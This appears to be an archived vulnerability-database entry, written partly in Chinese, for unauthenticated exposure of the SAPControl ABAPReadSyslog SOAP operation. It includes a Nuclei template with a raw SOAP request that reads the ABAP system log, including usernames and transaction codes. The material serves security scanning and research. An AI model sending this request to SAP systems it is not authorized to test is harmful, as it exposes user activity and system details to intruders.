---
title: 'sap-abapreadsyslog-disclosure: SAPControl ABAPReadSyslog - Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: SAPControl ABAPReadSyslog
published: '2026-02-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-abapreadsyslog-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/ofkSxO72NBSDcqNUyGlKQSzUkc7ghDLelPQ_5IP-hmgBJSfme13LLsc3diDr7OhmKBgb0PgkEyC2CHtHEn0I9YgZmYsPJJ5Bdh4odP7P6Ur_YQ
references:
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-abapreadsyslog-disclosure_28817
- https://s4e.io/tools/sapcontrol-abapreadsyslog-disclosure-detection-scanner
- https://github.com/l4rm4nd/SAP-Nuclei-Templates
- https://github.com/rapid7/metasploit-framework/blob/master/modules/auxiliary/scanner/sap/sap_mgmt_con_abaplog.rb
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://gist.github.com/gibsonxavier/c6da760f57e062397e52400936ca5797
- https://www.neteye-blog.com/2017/03/sap-monitoring-experiences-with-sapcontrol-and-check_sap_health/
- https://cve.imfht.com/poc_detail/eae65c210947bcb913f1ec806307baf463f503d6
---

# sap-abapreadsyslog-disclosure: SAPControl ABAPReadSyslog - Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ofkSxO72NBSDcqNUyGlKQSzUkc7ghDLelPQ_5IP-hmgBJSfme13LLsc3diDr7OhmKBgb0PgkEyC2CHtHEn0I9YgZmYsPJJ5Bdh4odP7P6Ur_YQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SAPControl ABAPReadSyslog
- **收录日期**：2026-02-24
- **PoC 状态**：Public

## 描述

Detected SAP systems where the SAPControl SOAP web service exposes the ABAPReadSyslog operation without authentication. ABAPReadSyslog returns the ABAP system log (equivalent to transaction SM21) via SAPControl sapstartsrv and includes fields such as client, username, transaction code, message number, free-text message and severity.

## PoC

```yaml
id: sap-abapreadsyslog-disclosure

info:
  name: SAPControl ABAPReadSyslog - Disclosure
  author: LRVT,l4rm4nd
  severity: medium
  description: |
    Detected SAP systems where the SAPControl SOAP web service exposes the ABAPReadSyslog operation without authentication. ABAPReadSyslog returns the ABAP system log (equivalent to transaction SM21) via SAPControl sapstartsrv and includes fields such as client, username, transaction code, message number, free-text message and severity.
  reference:
    - https://my-handshake.blogspot.com/2011/03/sapcontrol-webmethods-list.html
    - https://gist.github.com/c6da760f57e062397e52400936ca5797
    - https://exchange.icinga.com/kai_ks/check_sap_hostctrl
  metadata:
    max-request: 1
  tags: misconfig,sap,sapcontrol,soap,log,disclosure

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=UTF-8
        SOAPAction: '""'

        <?xml version="1.0" encoding="utf-8"?>
        <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/">
          <SOAP-ENV:Header>
            <sapsess:Session xmlns:sapsess="http://www.sap.com/webas/630/soap/features/session/">
              <enableSession>true</enableSession>
            </sapsess:Session>
          </SOAP-ENV:Header>
          <SOAP-ENV:Body>
            <ns1:ABAPReadSyslog xmlns:ns1="urn:SAPControl"></ns1:ABAPReadSyslog>
          </SOAP-ENV:Body>
        </SOAP-ENV:Envelope>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<item>"
          - "<Time>"
          - "<Text>"
          - "ABAPReadSyslogResponse"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402203f03badbd3a0e0d08f367cf8c2f8db314cfbc0aaf72c9e9804ea62dc1d590b2a0220691019a9a2cfbaa9277de44c1c18a499e39ff25f0b82c23e5bab4db6e3aeacde:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sap-abapreadsyslog-disclosure-sapcontrol-abapreadsyslog-disclosure.yaml`](../../pocs/2026/2026_sap-abapreadsyslog-disclosure-sapcontrol-abapreadsyslog-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-abapreadsyslog-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-abapreadsyslog-disclosure_28817
- https://s4e.io/tools/sapcontrol-abapreadsyslog-disclosure-detection-scanner
- https://github.com/l4rm4nd/SAP-Nuclei-Templates
- https://github.com/rapid7/metasploit-framework/blob/master/modules/auxiliary/scanner/sap/sap_mgmt_con_abaplog.rb
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://gist.github.com/gibsonxavier/c6da760f57e062397e52400936ca5797
- https://www.neteye-blog.com/2017/03/sap-monitoring-experiences-with-sapcontrol-and-check_sap_health/
- https://cve.imfht.com/poc_detail/eae65c210947bcb913f1ec806307baf463f503d6
